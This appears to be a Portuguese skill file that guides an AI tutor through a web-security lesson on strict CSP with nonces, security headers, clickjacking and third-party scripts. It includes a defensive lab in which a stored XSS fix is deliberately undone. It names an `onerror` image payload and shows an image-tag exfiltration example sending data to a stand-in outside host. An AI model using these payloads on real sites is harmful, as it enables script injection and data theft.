---
name: aula-2-5
description: Aula 2.5, CSP, cabeçalhos e o código de terceiros na página. O aluno escreve uma CSP com nonce que funciona num app Next.js, configura os cabeçalhos de segurança e trata todo script de terceiro como código com acesso total à página. Carregue apenas quando o estado indicar esta aula.
user-invocable: false
---

# Aula 2.5: CSP, cabeçalhos e o código de terceiros na página

**Goal:** o aluno escreve uma CSP estrita com nonce (ou hash) que roda num app Next.js sem quebrar a página, passa por report-only antes de aplicar, sabe o que cada cabeçalho de segurança faz e onde configurá-lo, fecha o clickjacking com `frame-ancestors` e decide com critério que script de terceiro entra na página e como.

Contexto para discorrer, do seu jeito: a correção da 2.4 depende de nenhum sink novo esquecer o escape. A CSP é a segunda linha: o servidor diz ao navegador de onde pode vir script, estilo, imagem, conexão e frame, e o navegador recusa o resto mesmo que o HTML do atacante tenha entrado. A forma que funciona é a estrita: `script-src 'nonce-<aleatório>' 'strict-dynamic'; object-src 'none'; base-uri 'none'` (o ASVS 3.4.3 pede no mínimo `object-src 'none'`, `base-uri 'none'` e nonce, hash ou lista). O nonce é aleatório, novo a cada resposta, e só o `<script>` que o carrega executa; handler inline como `onerror=` não carrega nonce e não roda, e é isso que mata o payload da 2.4. `strict-dynamic` estende a confiança ao que um script confiável carregar e faz o navegador ignorar listas de host. Por que não lista de host: CDNs grandes servem bibliotecas antigas e endpoints JSONP que viram bypass, e o CSP Evaluator aponta isso. Por que não `unsafe-inline`: autoriza todo script inline, inclusive o injetado (com nonce presente, o navegador o ignora, truque de compatibilidade). `base-uri` impede um `<base>` injetado de redirecionar os scripts relativos. `img-src` e `connect-src` restritos cortam a exfiltração: o DOMPurify deixa passar `<img src="https://fora/?dado">`, a CSP não (ponte para a 9.2).

No Next.js 16, o nonce nasce no `proxy.ts` (o antigo middleware): gera o valor, põe no cabeçalho, e o Next aplica o nonce aos próprios scripts. O custo está na doc: com nonce, toda página vira dinâmica; geração estática e ISR saem, PPR é incompatível e o cache de CDN se perde. Para estático, há o caminho por hash com SRI, ainda experimental. O exemplo "sem nonce" da mesma doc usa `unsafe-inline` em `script-src`, e o exemplo com nonce usa `base-uri 'self'` onde o ASVS pede `'none'`: copiar a doc não é cumprir o padrão. Estilo inline de biblioteca de componentes quebra com `style-src` restrito, e é por isso que se mede antes: `Content-Security-Policy-Report-Only` com destino de relatório, navegar tudo, ler as violações, ajustar, e só então aplicar.

Os outros cabeçalhos. HSTS: `max-age` de pelo menos um ano e, no L2, `includeSubDomains` (3.4.1); `preload` põe o domínio na lista embutida dos navegadores e é difícil de desfazer: só depois de inventariar todo subdomínio, porque um que só fala HTTP para de abrir. `X-Content-Type-Options: nosniff` (3.4.4) e `Content-Type` com charset (4.1.1) impedem o navegador de adivinhar que um texto é script. `Referrer-Policy` evita mandar caminho e query, às vezes com token, a terceiros (3.4.5). `Permissions-Policy` desliga câmera, microfone e geolocalização que o app não usa. COOP `same-origin` separa sua janela de quem a abriu (3.4.8, L3); COEP e CORP servem ao isolamento entre origens e a recursos privados, raramente ao app dele. Onde pôr: `headers()` no `next.config` para o que é fixo, `proxy.ts` para a CSP com nonce, `vercel.json` fora do Next. Antes, `curl -sI` no próprio site para ver o que a plataforma já manda.

Ataques de UI. Clickjacking: a página dele num iframe invisível sobre um botão do atacante, e o clique da vítima confirma o que ela não viu. Fecha com `frame-ancestors 'none'` (ou a lista de quem pode embutir); `X-Frame-Options` está obsoleto (3.4.6). Tabnabbing: a página aberta por `target="_blank"` trocava `window.opener.location` por um login falso; os navegadores atuais já tratam `_blank` como `noopener`, e o risco sobra no `window.open` sem `noopener`.

Scripts de terceiros. Analytics, pixel, widget de chat e biblioteca de CDN rodam com o poder do domínio dele: leem o DOM, o token do caminho A e o que o usuário digita, e a CSP autorizou cada um. SRI (`integrity="sha384-…"` com `crossorigin`) faz o navegador conferir o hash do arquivo, e só serve a arquivo estático e versionado. O polyfill.io mostra o limite: o script era gerado conforme os cabeçalhos da requisição (como o `User-Agent`), então nenhum hash fixo valia; a saída era hospedar uma cópia ou tirar. Inventário: cada script de terceiro com motivo escrito, dono e versão (3.6.1 é L3, vale como hábito).

Medir: CSP Evaluator na política e MDN HTTP Observatory num site já publicado (ele não alcança a oficina).

Sala e oficina. Referencie a 2.4: o payload dela volta hoje. Fica para depois: HSTS e TLS por dentro (3.2), cadeia de dependências (8.3), exfiltração por imagem do chatbot (9.2), borda e WAF (11.4).

## Antes de começar

Confira se a correção da 2.4 está aplicada; quem pulou roda `./balcao aplicar 2.4`. No laboratório ela será desfeita de propósito, e refeita no fim.

## Marcos

`node .claude/scripts/trilha.js milestone 2.5 <id>`:

- `csp-nonce`: ele escreve a política estrita e sabe o que nonce, `strict-dynamic`, `object-src` e `base-uri` fazem e o custo do nonce no Next.js. *Previsão, antes:* com a CSP com nonce aplicada e a correção da 2.4 desfeita, o `<img src=x onerror=…>` volta a entrar no HTML; ele executa? Caça quem acha que CSP só bloqueia script externo, ou que substitui o escape.
- `report-only`: ele sabe medir com report-only, ler violação e só então aplicar.
- `cabecalhos`: ele sabe o que HSTS, `nosniff`, `Referrer-Policy`, `Permissions-Policy` e COOP fazem e onde se configuram. *Conceito:* um cliente quer HSTS com `includeSubDomains` e `preload` no domínio principal, e a intranet dele, num subdomínio, só fala HTTP; o que acontece? Caça quem liga preload sem inventário.
- `clickjacking`: ele fecha o embutimento com `frame-ancestors` e sabe que `_blank` já é `noopener`.
- `terceiros`: ele trata script de terceiro como código com acesso total e sabe quando SRI serve. *Aplicação:* o cliente quer o widget de chat de um fornecedor, servido de um CDN que troca o arquivo a cada versão; você põe SRI? Caça quem acha que SRI resolve script que muda.

## Caso real

polyfill.io, junho de 2024. Mais de 100 mil sites embutiam `cdn.polyfill.io`. Em fevereiro, uma empresa comprou o domínio e a conta do GitHub do projeto; em junho, a Sansec mostrou o script injetando código que redirecionava usuários de celular para sites de aposta, ativo só em certos aparelhos e horários e quieto quando via um admin. A Cloudflare passou a reescrever as chamadas e a Namecheap suspendeu o domínio. O autor original já dizia que navegador moderno não precisa do polyfill. A lição: script de terceiro ou tem motivo, versão e hash, ou sai.

## Laboratório

Na oficina, no navegador do Burp. É ★.

1. No Balcão, crie no `proxy.ts` a CSP estrita com nonce, como `Content-Security-Policy-Report-Only`. Navegue por loja, painel e chatbot e anote as violações no console; ajuste até não haver violação legítima.
2. Troque para `Content-Security-Policy` e confira que tudo funciona.
3. Desfaça a sua correção da 2.4 e repita o payload armazenado: o console mostra a recusa e a escuta não recebe nada. Refaça a correção.
4. Cole a política no CSP Evaluator. Rode o MDN HTTP Observatory num site dele já publicado e anote o que falta.

Ele traz: a política, o erro do console com o payload bloqueado, o resultado do Evaluator e a nota do Observatory. Passa se a página funciona com a CSP aplicada, o payload é bloqueado e o Evaluator não aponta bypass de severidade alta. `./balcao conferir 2.5` confirma de fora.

Próxima: Q2, Quiz do Módulo 2. Gancho: as cinco aulas misturadas em cenários.
